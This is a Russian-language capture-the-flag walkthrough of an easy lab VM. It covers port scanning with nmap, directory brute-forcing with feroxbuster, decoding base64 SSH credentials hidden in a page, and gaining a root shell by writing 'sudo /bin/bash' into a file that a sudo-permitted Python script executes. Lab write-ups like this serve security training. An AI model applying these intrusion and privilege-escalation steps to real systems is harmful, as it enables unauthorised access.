Цель - Найти все флаги(получить права доступа пользователя root)(сложность: Easy)

Решение:

1.Узнаём IP-адрес жертвы:
```bash
  sudo netdiscover -r 10.0.2.0/24
```
10.0.2.14

2.Сканируем порты жертвы:
```bash
  nmap -sS -sC -sV -v -p- 10.0.2.14 -oN MeowEasyCTF_nmap
```
```bash
  Starting Nmap 7.99 ( https://nmap.org ) at 2026-07-30 09:20 -0400
  NSE: Loaded 158 scripts for scanning.
  NSE: Script Pre-scanning.
  Initiating NSE at 09:20
  Completed NSE at 09:20, 0.00s elapsed
  Initiating NSE at 09:20
  Completed NSE at 09:20, 0.00s elapsed
  Initiating NSE at 09:20
  Completed NSE at 09:20, 0.00s elapsed
  Initiating ARP Ping Scan at 09:20
  Scanning 10.0.2.14 [1 port]
  Completed ARP Ping Scan at 09:20, 0.04s elapsed (1 total hosts)
  Initiating Parallel DNS resolution of 1 host. at 09:20
  Completed Parallel DNS resolution of 1 host. at 09:20, 2.00s elapsed
  Initiating SYN Stealth Scan at 09:20
  Scanning 10.0.2.14 [65535 ports]
  Discovered open port 80/tcp on 10.0.2.14
  Discovered open port 22/tcp on 10.0.2.14
  SYN Stealth Scan Timing: About 16.47% done; ETC: 09:23 (0:02:37 remaining)
  SYN Stealth Scan Timing: About 38.04% done; ETC: 09:23 (0:01:39 remaining)
  Completed SYN Stealth Scan at 09:22, 122.64s elapsed (65535 total ports)
  Initiating Service scan at 09:22
  Scanning 2 services on 10.0.2.14
  Completed Service scan at 09:22, 6.13s elapsed (2 services on 1 host)
  NSE: Script scanning 10.0.2.14.
  Initiating NSE at 09:22
  Completed NSE at 09:22, 5.03s elapsed
  Initiating NSE at 09:22
  Completed NSE at 09:22, 0.01s elapsed
  Initiating NSE at 09:22
  Completed NSE at 09:22, 0.00s elapsed
  Nmap scan report for 10.0.2.14
  Host is up (0.0010s latency).
  Not shown: 65532 filtered tcp ports (no-response)
  PORT   STATE  SERVICE VERSION
  21/tcp closed ftp
  22/tcp open   ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.10 (Ubuntu Linux; protocol 2.0)
  | ssh-hostkey: 
  |   256 41:05:53:b4:d7:27:6c:db:38:6d:86:83:25:56:75:38 (ECDSA)
  |_  256 53:e6:7d:8b:17:90:9c:c5:ae:18:38:03:47:e5:c7:38 (ED25519)
  80/tcp open   http    Apache httpd 2.4.52 ((Ubuntu))
  |_http-server-header: Apache/2.4.52 (Ubuntu)
  | http-methods: 
  |_  Supported Methods: GET POST OPTIONS HEAD
  |_http-title: Error 420
  MAC Address: 08:00:27:9D:66:EF (Oracle VirtualBox virtual NIC)
  Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
  
  NSE: Script Post-scanning.
  Initiating NSE at 09:22
  Completed NSE at 09:22, 0.00s elapsed
  Initiating NSE at 09:22
  Completed NSE at 09:22, 0.00s elapsed
  Initiating NSE at 09:22
  Completed NSE at 09:22, 0.00s elapsed
  Read data files from: /usr/share/nmap
  Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
  Nmap done: 1 IP address (1 host up) scanned in 136.21 seconds
             Raw packets sent: 131161 (5.771MB) | Rcvd: 97 (3.876KB)
```

3.Перейдём на страницу http этого ip:
<img width="1920" height="946" alt="image" src="https://github.com/user-attachments/assets/635bb3d0-325d-4cbb-acc6-3a7e0751b7e6" />
После этого сразу взглянем, на всякий случай, на страницу разработчика:
<img width="1920" height="946" alt="image" src="https://github.com/user-attachments/assets/8eb0ef6e-ad30-492b-aa3c-c0ecc71d4f84" />
Первый флаг найден!

4.Используем брутфорс директорий по 80му порту:
```bash
  feroxbuster -u http://10.0.2.14/
```
```bash
   ___  ___  __   __     __      __         __   ___
  |__  |__  |__) |__) | /  `    /  \ \_/ | |  \ |__
  |    |___ |  \ |  \ | \__,    \__/ / \ | |__/ |___
  by Ben "epi" Risher 🤓                 ver: 2.13.1
  ───────────────────────────┬──────────────────────
   🎯  Target Url            │ http://10.0.2.14/
   🚩  In-Scope Url          │ 10.0.2.14
   🚀  Threads               │ 50
   📖  Wordlist              │ /usr/share/feroxbuster/raft-medium-directories.txt
   👌  Status Codes          │ All Status Codes!
   💥  Timeout (secs)        │ 7
   🦡  User-Agent            │ feroxbuster/2.13.1
   💉  Config File           │ /etc/feroxbuster/ferox-config.toml
   🔎  Extract Links         │ true
   🏁  HTTP methods          │ [GET]
   🔃  Recursion Depth       │ 4
  ───────────────────────────┴──────────────────────
   🏁  Press [ENTER] to use the Scan Management Menu™
  ──────────────────────────────────────────────────
  404      GET        9l       31w      271c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
  403      GET        9l       28w      274c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
  200      GET       61l      132w     1509c http://10.0.2.14/
  301      GET        9l       28w      307c http://10.0.2.14/secret => http://10.0.2.14/secret/
  [####################] - 20s    60002/60002   0s      found:2       errors:5122   
  [####################] - 19s    30000/30000   1551/s  http://10.0.2.14/ 
  [####################] - 19s    30000/30000   1554/s  http://10.0.2.14/secret/
```

5.Зайдём в директорию /secret:
<img width="1920" height="946" alt="image" src="https://github.com/user-attachments/assets/61eb8e35-3cc7-4cf9-8dd0-803546b2af45" />
но мы не проверили страницу разработчика
<img width="1920" height="946" alt="image" src="https://github.com/user-attachments/assets/33d781a2-524e-420d-a8c6-65dac787c5a1" />
Ого, мы нашли, зашифрованную в виде base64, какую то информацию! (Кстати, если заметить, что этот текст определяется как "hidden-text", то прочитать секретную строку на самой странице можно, выделив всё пространство страницы с помощью Ctrl + A):
<img width="1920" height="946" alt="image" src="https://github.com/user-attachments/assets/45428a8d-7007-4c8e-a67c-09f778c971c6" />

6.Далее, декодируем строку:
<img width="1920" height="946" alt="image" src="https://github.com/user-attachments/assets/65ba762f-c6f3-4567-91dc-acbf07c68eb5" />
Это, по-видимому логин и пароль для подключения по ssh

7.Пробуем, с полученными данными подключиться по ssh:
```bash
  ssh heisenberg@10.0.2.14       
  heisenberg@10.0.2.14's password: 
  Welcome to Ubuntu 22.04.4 LTS (GNU/Linux 5.15.0-116-generic x86_64)
  
   * Documentation:  https://help.ubuntu.com
   * Management:     https://landscape.canonical.com
   * Support:        https://ubuntu.com/pro
  
    System information as of Mon Jul 20 01:58:11 PM UTC 2026
  
    System load:  0.0               Processes:               108
    Usage of /:   48.9% of 9.75GB   Users logged in:         0
    Memory usage: 12%               IPv4 address for enp0s3: 10.0.2.14
    Swap usage:   0%
  
  
  Expanded Security Maintenance for Applications is not enabled.
  
  30 updates can be applied immediately.
  To see these additional updates run: apt list --upgradable
  
  Enable ESM Apps to receive additional future security updates.
  See https://ubuntu.com/esm or run: sudo pro status
  
  
  The list of available updates is more than a week old.
  To check for new updates run: sudo apt update
  
  Last login: Mon Jul 20 13:58:11 2026 from 10.0.2.15
  heisenberg@ctf:~$
```

8.Далее проверяем id, whoami и sudo -l:
```bash
  heisenberg@ctf:~$ id
  uid=1000(heisenberg) gid=1000(heisenberg) groups=1000(heisenberg),4(adm),24(cdrom),30(dip),46(plugdev),110(lxd)
  heisenberg@ctf:~$ sudo -l
  Matching Defaults entries for heisenberg on ctf:
      env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin, use_pty
  
  User heisenberg may run the following commands on ctf:
      (ALL) NOPASSWD: /usr/bin/python3 /home/heisenberg/stuff/script.py
```

9.Отлично. У нас есть команды, которые можно использовать без ввода пароля от sudo. Для начала, рассмотрим директорию, где лежит второй исполняемый файл и просто исследуем её:
```bash
  heisenberg@ctf:~$ ls
  stuff
  heisenberg@ctf:~$ cd stuff/
  heisenberg@ctf:~/stuff$ ls
  command.txt  flag2.py  script.py
  heisenberg@ctf:~/stuff$ ls -la
  total 20
  drwxrwxr-x 2 heisenberg heisenberg 4096 Jul 30 13:31 .
  drwxr-x--- 6 heisenberg heisenberg 4096 Jul 20 13:50 ..
  -rwxr-xr-x 1 heisenberg heisenberg   32 Jul 20 14:07 command.txt
  -rw-rw-r-- 1 heisenberg heisenberg  341 Jul 30 13:31 flag2.py
  -rwxr-xr-x 1 heisenberg heisenberg  174 Jul 20 14:07 script.py
  heisenberg@ctf:~/stuff$ cat flag2.py 
  #Сможете ли вы получить флаг?
  
  import base64
  
  flag = "Q1RGe3kwdV9HMHRfMXR9" #base64?
  
  def main_function():
  
      if 1 ==1:
          print(flag)
          #decode = base64.b64decode(flag).decode('utf-8')
          #print(decode)
  
      else:
          print("Сможете ли вы получить флаг?")
  
  
  main_function()
```
Отлично, мы нашли 2й флаг, но чтобы его получить нужно убрать решётку перед decode и, исполнив файл flag2.py, получим наш флаг:
```bash
  heisenberg@ctf:~/stuff$ python3 flag2.py 
  Q1RGe3kwdV9HMHRfMXR9
  CTF{y0u_G0t_1t}
```

10.Из id и sudo -l очевидно, что мы не обладаем на данный момент правами пользователя root => мы не можем зайти в директорию root(где, скорее всего и лежит последний файл). Но, вспомним, что у нас в папке есть ещё 2 файла и мы их можем рассмотреть:
```bash
  heisenberg@ctf:~/stuff$ cat script.py 
  import os
  
  def run_command():
      with open("command.txt", "r") as f:
          command = f.read().strip()
      os.system(command)
  
  if __name__ == "__main__":
      run_command()
  heisenberg@ctf:~/stuff$ cat command.txt
  echo "hello world"
  heisenberg@ctf:~/stuff$ python3 script.py 
  hello world
```
Ага, у нас есть исполняемый файл от имени root, в котором есть взаимодействие с системой(os.system(command)) и который, с помощью скрипта, запускает команды, прописанные в command.txt. Воспользуемся этим и добавим в command.txt команду запуска новой оболочки (shell) с правами суперпользователя (root), чтобы было так:
```bash
  echo "hello world" && sudo /bin/bash
```
11.Теперь осталось запустить скрипт, используя данные из sudo -l:
```bash
  sudo /usr/bin/python3 /home/heisenberg/stuff/script.py
```
```bash
hello world
root@ctf:/home/heisenberg/stuff# cd /
root@ctf:/# sudo -l
Matching Defaults entries for root on ctf:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin, use_pty

User root may run the following commands on ctf:
    (ALL : ALL) ALL
    (ALL : ALL) ALL
root@ctf:/# cd root
root@ctf:~# ls
flag3.txt  snap
root@ctf:~# cat flag3.txt 
CTF{Y0U_AR3_R00T}
```
И вот мы нашли последний 3ий флаг)
